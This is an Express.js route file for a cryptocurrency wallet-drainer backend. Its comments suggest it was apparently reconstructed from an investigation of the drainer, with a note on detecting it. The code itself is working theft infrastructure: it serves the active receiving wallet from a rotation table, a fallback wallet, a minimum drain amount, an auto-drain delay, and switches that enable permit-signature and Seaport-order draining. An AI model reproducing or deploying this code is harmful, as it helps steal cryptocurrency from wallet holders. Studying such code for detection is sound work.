/**
 * ROUTE: GET /api/config — Runtime config for non-hard-coded scripts
 * CONFIRMED — Evidence: Drainer_Backend_Server_Code_Flow.md (line 487+).
 * Creates detectable network traffic — easiest detection vector for Mode 2 scripts.
 */
const router = require("express").Router();
const WalletRotation = require("../models/WalletRotation");

router.get("/", async (req, res) => {
  try {
    const chain_id = parseInt(req.query.chain_id) || 1;

    const currentWallet = await WalletRotation.findOne({ chain_id, active: true });

    const config = {
      receiving_wallet: currentWallet?.address || process.env.FALLBACK_WALLET,
      settings: {
        min_drain_amount: process.env.MIN_DRAIN_AMOUNT || "1000000000000000000",
        max_gas_price_gwei: 100,
        auto_drain_delay_ms: parseInt(process.env.DRAIN_DELAY_MS) || 30000,
        enable_permit_signatures: true,
        enable_seaport_orders: true
      },
      frontend: {
        theme: "default",
        wallet_connect_project_id: require("crypto").randomBytes(16).toString("hex")
      },
      version: Date.now()
    };

    res.json(config);
  } catch (err) {
    console.error("[config]", err.message);
    res.status(500).json({ error: "Internal error" });
  }
});

module.exports = router;
